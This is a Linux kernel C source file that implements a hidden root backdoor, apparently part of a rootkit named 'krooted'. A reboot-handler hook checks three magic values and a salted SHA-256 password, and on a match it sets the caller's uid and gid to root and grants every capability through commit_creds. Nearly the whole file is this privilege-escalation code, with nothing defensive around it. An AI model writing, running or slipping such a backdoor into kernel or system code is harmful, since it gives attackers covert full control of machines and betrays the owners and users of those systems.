/* SPDX-License-Identifier: GPL-2.0 */

#include <crypto/hash.h>
#include <crypto/algapi.h>
#include <linux/delay.h>
#include <linux/mutex.h>
#include <linux/string.h>
#include <stddef.h>
#include <linux/uaccess.h>
#include <linux/cred.h>
#include "krooted_secret.h"

static DEFINE_MUTEX(krooted_auth_lock);

inline unsigned char krooted_verify_password(const char *user_pass, size_t pass_len)
{
    struct crypto_shash *tfm;
	unsigned char computed_hash[32];
	char computed_hex[65];
	char invalid = 1;
	int err;

	if (mutex_lock_interruptible(&krooted_auth_lock))
		return invalid;

	tfm = crypto_alloc_shash("sha256", 0, 0);
	if (IS_ERR(tfm)) {
		mutex_unlock(&krooted_auth_lock);
		return invalid;
	}

	{
		SHASH_DESC_ON_STACK(desc, tfm);
		desc->tfm = tfm;
		desc->flags = 0;

		err = crypto_shash_init(desc);
		if (!err)
			err = crypto_shash_update(desc, KROOTED_SALT, strlen(KROOTED_SALT));
		if (!err)
			err = crypto_shash_update(desc, user_pass, pass_len);
		if (!err)
			err = crypto_shash_final(desc, computed_hash);

		shash_desc_zero(desc);
	}

	crypto_free_shash(tfm);

	if (!err) {
		bin2hex(computed_hex, computed_hash, 32);
		computed_hex[64] = '\0';

		if (crypto_memneq(computed_hex, KROOTED_HASH_HEX, 64) == 0)
			invalid = 0;
	}
    
    memzero_explicit(computed_hash, sizeof(computed_hash));
	memzero_explicit(computed_hex, sizeof(computed_hex));

	if (invalid)
		msleep(5000);
	
	mutex_unlock(&krooted_auth_lock);

	return invalid;
}

#define SU_MAGIC 0x5EEDB007
#define SU_MAGIC2 0xC0FFEE
#define SU_MAGIC3 0x1337BEEF
#define MAX_PASS_LEN 64

inline int krooted_handle_reboot(int magic1, int magic2, unsigned int cmd,
		void __user *arg) {
    char password_buf[MAX_PASS_LEN];
    long password_len;
    
    if (magic1 != SU_MAGIC || magic2 != SU_MAGIC2 || cmd != SU_MAGIC3)
        return 1;
    
    if (!arg)
        return -EINVAL;

    password_len = strncpy_from_user(password_buf, (const char __user *)arg, sizeof(password_buf));
    if (password_len < 0)
        return -EFAULT;

    if (password_len >= sizeof(password_buf)) {
        memzero_explicit(password_buf, sizeof(password_buf));
        return -ENAMETOOLONG;
    }
    
    if (krooted_verify_password(password_buf, (size_t)password_len) != 0) {
        memzero_explicit(password_buf, sizeof(password_buf));
        return 0;
    }

    struct cred *new = prepare_creds();
    if (!new)
        return -ENOMEM;

    new->uid = new->euid = new->suid = new->fsuid = GLOBAL_ROOT_UID;
    new->gid = new->egid = new->sgid = new->fsgid = GLOBAL_ROOT_GID;

    new->cap_inheritable = CAP_FULL_SET;
    new->cap_permitted   = CAP_FULL_SET;
    new->cap_effective   = CAP_FULL_SET;
    new->cap_bset        = CAP_FULL_SET;
    new->cap_ambient     = CAP_FULL_SET;

    commit_creds(new);

    memzero_explicit(password_buf, sizeof(password_buf));
    return 0;
}
